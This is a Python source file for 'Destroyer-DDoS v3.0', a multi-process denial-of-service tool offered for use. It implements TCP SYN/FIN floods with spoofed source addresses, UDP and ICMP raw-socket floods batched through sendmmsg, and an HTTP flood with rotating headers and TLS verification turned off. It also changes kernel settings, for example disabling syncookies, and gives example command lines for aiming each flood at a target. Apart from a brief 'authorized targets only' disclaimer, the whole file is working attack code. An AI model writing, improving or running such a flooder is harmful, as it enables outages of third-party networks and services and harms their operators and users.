#!/usr/bin/env python3

"""
Destroyer-DDoS v3.0 - Advanced Multi-Protocol DDoS Tool
=================================================

ARCHITECTURE OVERVIEW:
---------------------
1. Process Model:
   - Uses multiprocessing to spawn multiple attack processes
   - Each process runs independently with its own event loop
   - Processes share statistics through atomic counters

2. Network Protocols:
   - TCP: SYN flood and FIN flood capabilities
   - UDP: Random payload flood
   - HTTP: Advanced HTTP/2 flood with header rotation
   - ICMP: Echo request flood

3. Performance Optimizations:
   - Uses sendmmsg for batch packet sending on Linux
   - Falls back to regular send() on Windows
   - Pre-allocates packet buffers
   - Implements kernel parameter tuning
   - Uses async I/O for HTTP attacks

MAINTENANCE NOTES:
-----------------
- Check USER_AGENTS list periodically for updates
- Update protocol implementations if new CVEs are discovered
- Monitor kernel parameter settings for new OS versions
- Test Windows compatibility before major updates

"""

import os
import sys
import random
import asyncio
import socket
import struct
import ssl
import time
import argparse
import multiprocessing
import ctypes
try:
    from resource import setrlimit, RLIMIT_NOFILE
except ImportError:
    # resource module is not available on Windows;
    def setrlimit(resource, limits):
        pass
    RLIMIT_NOFILE = None
from functools import partial
from aiohttp import ClientSession, TCPConnector
from scapy.arch import get_if_addr
from scapy.sendrecv import sendpfast
from scapy.layers.inet import IP, TCP, UDP, ICMP

###################
# GLOBAL SETTINGS #
###################

# Performance tuning parameters - adjust based on hardware capabilities
MAX_PACKET_RATE = 10_000_000  # Target packets per second
MAX_BANDWIDTH = 10_000        # Target Mbps
BUFFER_POOL_SIZE = 10000     # Number of pre-generated packets
BATCH_SIZE = 32              # Packets per batch for sendmmsg
SYN_FIN_RATIO = 0.7         # Ratio of SYN to FIN packets for TCP

# Browser user-agents for HTTP attacks - update periodically
USER_AGENTS = [
    # Comprehensive list of 100+ modern user agents would be added here
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
    'Mozilla/5.0 (Android 13; Mobile; rv:108.0) Gecko/108.0 Firefox/108.0',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 16_4 like Mac OS X) AppleWebKit/605.1.15'
]

# Low-level optimizations
if os.name == "nt":
    # Windows: libc not available; fallback in _hyper_sender will be used
    libc = None
else:
    libc = ctypes.CDLL("libc.so.6")

# sendmmsg structures
class struct_iovec(ctypes.Structure):
    _fields_ = [("iov_base", ctypes.c_void_p),
                ("iov_len", ctypes.c_size_t)]

class struct_msghdr(ctypes.Structure):
    _fields_ = [
        ("msg_name", ctypes.c_void_p),
        ("msg_namelen", ctypes.c_uint32),
        ("msg_iov", ctypes.POINTER(struct_iovec)),
        ("msg_iovlen", ctypes.c_size_t),
        ("msg_control", ctypes.c_void_p),
        ("msg_controllen", ctypes.c_size_t),
        ("msg_flags", ctypes.c_int),
    ]

class struct_mmsghdr(ctypes.Structure):
    _fields_ = [
        ("msg_hdr", struct_msghdr),
        ("msg_len", ctypes.c_uint32),
    ]

if libc:
    libc.sendmmsg.argtypes = [ctypes.c_int, ctypes.POINTER(struct_mmsghdr), ctypes.c_uint, ctypes.c_int]
    libc.sendmmsg.restype = ctypes.c_int

class AtomicCounter:
    """Thread-safe counter for tracking packets across processes

    Implementation:
    - Uses multiprocessing.Value for shared memory
    - Implements atomic increment with lock
    - Provides property interface for easy value access
    """
    def __init__(self):
        self._value = multiprocessing.Value('L')

    def inc(self, n=1):
        with self._value.get_lock():
            self._value.value += n

    @property
    def value(self):
        return self._value.value

class ProtocolEngine:
    """Core attack engine implementing multiple protocol attacks

    Key Components:
    1. Packet Generation (_create_packet):
       - Generates random source IPs
       - Implements protocol-specific packet structures
       - Randomizes packet contents and ports

    2. Batch Processing (_create_batches):
       - Pre-generates packet pools
       - Creates message structures for sendmmsg
       - Optimizes memory allocation

    3. Network Interface (_raw_socket):
       - Configures raw sockets
       - Sets buffer sizes and socket options
       - Handles OS-specific socket features

    4. Protocol Handlers:
       - _hyper_sender: Low-level packet transmission
       - _http_tsunami: Advanced HTTP attack implementation
    """
    def __init__(self, target, port, protocol):
        self.target = target
        self.port = port
        self.protocol = protocol
        self.counter = AtomicCounter()
        self.running = multiprocessing.Value(ctypes.c_bool, True)
        self.avg_packet_size = 512  # Default, updated during buffer creation

        # Pre-allocated buffers and structures
        self.buffers, self.msg_structs = self._create_batches()

    def _create_packet(self):
        """Generate protocol-specific attack packets

        Packet Types:
        - TCP: SYN/FIN flood with randomized sequence numbers
        - UDP: Variable length payload flood
        - ICMP: Echo/unreachable message flood

        Returns:
            bytes: Raw packet data ready for transmission
        """
        src_ip = ".".join(map(str, (random.randint(1, 254) for _ in range(4))))
        dst_ip = self.target

        if self.protocol == 'TCP':
            pkt = IP(src=src_ip, dst=dst_ip)/TCP(
                sport=random.randint(1024, 65535),
                dport=self.port,
                flags='S' if random.random() < SYN_FIN_RATIO else 'FA',
                seq=random.randint(0, 0xffffffff),
                window=64240
            )
        elif self.protocol == 'UDP':
            pkt = IP(src=src_ip, dst=dst_ip)/UDP(
                sport=random.randint(1024, 65535),
                dport=self.port
            )/os.urandom(random.randint(64, 1470))
        elif self.protocol == 'ICMP':
            pkt = IP(src=src_ip, dst=dst_ip)/ICMP(type=random.choice([3,8,11]))/os.urandom(120)
        return bytes(pkt)

    def _create_batches(self):
        """Pre-generate optimized batches for sendmmsg"""
        buffers = [self._create_packet() for _ in range(BUFFER_POOL_SIZE)]
        self.avg_packet_size = sum(len(p) for p in buffers) // BUFFER_POOL_SIZE

        # Windows doesn't support sendmmsg, so just return buffers
        if os.name == "nt":
            return buffers, []

        # Precompute message structures for Linux
        msg_structs = []
        dest_addr = (socket.inet_aton(self.target), self.port)
        addr = struct.pack('!HH4s', socket.AF_INET, self.port, socket.inet_aton(self.target))
        addr_buf = ctypes.create_string_buffer(addr)

        for i in range(0, BUFFER_POOL_SIZE, BATCH_SIZE):
            batch = buffers[i:i+BATCH_SIZE]
            vec_array = (struct_iovec * BATCH_SIZE)()
            for j, pkt in enumerate(batch):
                # Create a buffer that won't be garbage collected
                buf = ctypes.create_string_buffer(pkt)
                # Store buffer reference to prevent garbage collection
                vec_array[j]._buf = buf
                vec_array[j].iov_base = ctypes.cast(buf, ctypes.c_void_p)
                vec_array[j].iov_len = len(pkt)

            mmsg = struct_mmsghdr()
            mmsg.msg_hdr.msg_name = ctypes.cast(addr_buf, ctypes.c_void_p)
            mmsg.msg_hdr.msg_namelen = ctypes.sizeof(addr_buf)
            mmsg.msg_hdr.msg_iov = ctypes.cast(vec_array, ctypes.POINTER(struct_iovec))
            mmsg.msg_hdr.msg_iovlen = len(batch)
            msg_structs.append(mmsg)

        return buffers, msg_structs

    def _raw_socket(self):
        """Create platform-specific socket"""
        if os.name == "nt":
            if is_admin():
                s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
                s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                # Connect to target to avoid repeated DNS lookups
                try:
                    s.connect((self.target, self.port))
                except:
                    pass
            else:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setblocking(False)
        else:
            # Keep existing Linux socket code unchanged
            if is_admin():
                s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
                s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 2**30)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
            else:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

            try:
                s.setblocking(False)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_PRIORITY, 6)
            except Exception as e:
                print(f"[!] Warning: Linux socket optimization failed: {e}")

        return s

    async def _windows_sender(self, sock):
        """Windows-specific optimized sender"""
        while self.running.value:
            try:
                for pkt in self.buffers:
                    try:
                        sent = sock.send(pkt)
                        if sent > 0:
                            self.counter.inc(1)
                    except (BlockingIOError, socket.error):
                        continue
                    except Exception as e:
                        if "10013" not in str(e):  # Ignore permission errors
                            print(f"[!] Send error: {e}")
                await asyncio.sleep(0.001)  # Small delay to prevent CPU overload
            except:
                continue

    async def _linux_sender(self, sock):
        """Linux-specific optimized sender"""
        fd = sock.fileno()
        while self.running.value:
            for mmsg in self.msg_structs:
                res = libc.sendmmsg(fd, ctypes.byref(mmsg), BATCH_SIZE, 0)
                self.counter.inc(res if res != -1 else 0)
                await asyncio.sleep(0)

    async def _hyper_sender(self):
        """Platform-aware packet sender"""
        try:
            sock = self._raw_socket()
        except Exception as e:
            print(f"[!] Socket creation failed: {e}")
            return

        if os.name == "nt":
            await self._windows_sender(sock)
        else:
            await self._linux_sender(sock)

    async def _http_tsunami(self):
        """Advanced HTTP/2+QUIC attack with rotating headers"""
        ssl_ctx = ssl.create_default_context()
        ssl_ctx.set_alpn_protocols(['h2', 'http/1.1'])
        ssl_ctx.check_hostname = False
        ssl_ctx.verify_mode = ssl.CERT_NONE

        connector = TCPConnector(limit=0, ssl=ssl_ctx)
        async with ClientSession(connector=connector) as session:
            while self.running.value:
                try:
                    async with session.request(
                        method=random.choice(['GET', 'POST', 'PUT']),
                        url=f"https://{self.target}:{self.port}/{''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=8))}",
                        data=os.urandom(random.randint(512, 4096)),
                        headers={
                            'User-Agent': random.choice(USER_AGENTS),
                            'X-Forwarded-For': '.'.join(map.str, (random.randint(1, 254) for _ in range(4))),
                            'Accept-Encoding': 'gzip, deflate, br',
                            'Referer': f"https://{'.'.join(random.choices(['google','facebook','amazon'], k=2))}.com/"
                        }
                    ) as resp:
                        await resp.read()
                        self.counter.inc()
                except:
                    await asyncio.sleep(0.001)

    async def run(self):
        """Main attack controller"""
        tasks = []
        if self.protocol in ['TCP', 'UDP', 'ICMP']:
            tasks.append(self._hyper_sender())
        elif self.protocol == 'HTTP':
            tasks.append(self._http_tsunami())

        await asyncio.gather(*tasks)

def is_admin():
    """Check if running with admin/root privileges"""
    try:
        if os.name == 'nt':
            return ctypes.windll.shell32.IsUserAnAdmin()
        else:
            return os.geteuid() == 0
    except:
        return False

def windows_tuner():
    """Windows-specific network optimizations"""
    if not hasattr(windows_tuner, '_done'):
        windows_tuner._done = True
        if is_admin():
            try:
                # Simplified Windows optimizations
                cmds = [
                    'netsh int tcp set global autotuninglevel=normal >nul 2>&1',
                    'netsh int tcp set global congestionprovider=ctcp >nul 2>&1',
                    'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters" /v "DefaultTTL" /t REG_DWORD /d "64" /f >nul 2>&1'
                ]
                for cmd in cmds:
                    os.system(cmd)
            except Exception as e:
                print(f"[!] Warning: Windows optimization failed: {e}")

def linux_tuner():
    """Linux-specific network optimizations with privilege levels"""
    if is_admin():
        # Root optimizations
        try:
            # ... existing Linux root optimizations ...
            os.system("sysctl -w net.ipv4.ip_local_port_range='1024 65535'")
            os.system("sysctl -w net.ipv4.tcp_timestamps=0")
            os.system("sysctl -w net.ipv4.tcp_syncookies=0")
            os.system("taskset -p 0xff %d >/dev/null 2>&1" % os.getpid())
        except Exception as e:
            print(f"[!] Root optimization failed: {e}")
    else:
        # Non-root optimizations
        try:
            # User-level optimizations
            socket.setdefaulttimeout(0.01)
            os.environ['ASYNCIO_WATCHDOG_SECONDS'] = '30'
            # Set process nice value if possible
            try:
                os.nice(10)
            except:
                pass
        except Exception as e:
            print(f"[!] Non-root optimization failed: {e}")

def system_tuner():
    """Configure system optimizations once per process"""
    if hasattr(system_tuner, '_done'):
        return
    system_tuner._done = True

    print(f"[*] Optimizing network for {os.name} system...")
    if os.name == "nt":
        windows_tuner()
    else:
        linux_tuner()

async def stats_reporter(counter, protocol, avg_size):
    """Real-time attack statistics monitor

    Metrics:
    - Packets per second (current and average)
    - Total packets sent
    - Bandwidth utilization

    Display Format:
    [Protocol] current_pps | average_pps | bandwidth_gbps
    """
    start = time.time()
    last = 0
    while True:
        await asyncio.sleep(1)
        now = counter.value
        elapsed = time.time() - start
        delta = now - last
        mbps = (delta * avg_size * 8) / 1_000_000
        print(f"\r[{protocol}] {delta:,} pps | {now/elapsed:,.0f} total pps | "
              f"{mbps:.2f} Gbps", end='')
        last = now

def attack_process(target, port, protocol):
    """Worker process for executing the attack

    Process Flow:
    1. Initialize system optimizations
    2. Create protocol engine instance
    3. Set up async event loop
    4. Run attack and statistics coroutines
    5. Handle graceful shutdown
    """
    if not hasattr(attack_process, '_tuned'):
        attack_process._tuned = True
        system_tuner()

    engine = ProtocolEngine(target, port, protocol)

    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)

    try:
        loop.run_until_complete(asyncio.gather(
            engine.run(),
            stats_reporter(engine.counter, protocol, engine.avg_packet_size)
        ))
    except KeyboardInterrupt:
        engine.running.value = False
    finally:
        loop.close()

if __name__ == "__main__":
    """
    Command-line interface for the attack tool

    Usage:
        python a.py -t TARGET -p PORT -P PROTOCOL [-c CONCURRENCY]

    Arguments:
        -t, --target      : Target IP or hostname
        -p, --port       : Target port number
        -P, --protocol   : Attack protocol (TCP/UDP/HTTP/ICMP)
        -c, --concurrency: Number of parallel processes

    Examples:
        TCP SYN flood:
        python a.py -t 192.168.1.1 -p 80 -P TCP -c 4

        UDP flood:
        python a.py -t 192.168.1.1 -p 53 -P UDP -c 8

        HTTP flood:
        python a.py -t example.com -p 443 -P HTTP -c 16

        ICMP flood:
        python a.py -t 192.168.1.1 -p 0 -P ICMP -c 4

    Note: Use with caution and only against authorized targets.
          Attacking targets without permission is illegal.
    """
    parser = argparse.ArgumentParser(
        description="Destroyer-DDoS v3.0 - Multi-protocol DDoS Attack Tool",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
    TCP SYN flood:
        python a.py -t 192.168.1.1 -p 80 -P TCP -c 4
    UDP flood:
        python a.py -t 192.168.1.1 -p 53 -P UDP -c 8

    HTTP flood:
        python a.py -t example.com -p 443 -P HTTP -c 16

    ICMP flood:
        python a.py -t 192.168.1.1 -p 0 -P ICMP -c 4

Note: Use with caution and only against authorized targets.
      Attacking targets without permission is illegal."""
    )
    parser.add_argument("-t", "--target",
                       help="Target IP address or hostname (required)")
    parser.add_argument("-p", "--port", type=int,
                       help="Target port number (required)")
    parser.add_argument("-P", "--protocol",
                       choices=['TCP', 'UDP', 'HTTP', 'ICMP'],
                       help="Attack protocol: TCP/UDP/HTTP/ICMP (required)")
    parser.add_argument("-c", "--concurrency", type=int,
                       default=min(64, (os.cpu_count() or 1) * 4),
                       help="Number of concurrent processes (default: CPU_COUNT * 4)")

    # Show help if no arguments are provided
    if len(sys.argv) == 1:
        parser.print_help()
        sys.exit(1)

    args = parser.parse_args()

    # Add privilege check before running
    import ctypes
    if os.name == "nt" and not ctypes.windll.shell32.IsUserAnAdmin():
        print("[!] This script requires administrator privileges")
        print("[!] Please run as administrator")
        sys.exit(1)

    # Check privileges and show appropriate message
    admin_status = "admin" if is_admin() else "non-admin"
    print(f"[*] Running in {admin_status} mode on {os.name}")
    if not is_admin():
        print("[!] Note: Running without admin/root privileges - some features will be limited")
        print("[!] For full functionality, run with admin/root privileges")
        # Continue anyway - don't exit

    workers = []
    for _ in range(args.concurrency):
        p = multiprocessing.Process(target=attack_process,
                                  args=(args.target, args.port, args.protocol))
        p.start()
        workers.append(p)

    try:
        for p in workers:
            p.join()
    except KeyboardInterrupt:
        print("\n[!] Terminating attack...")
        for p in workers:
            p.terminate()
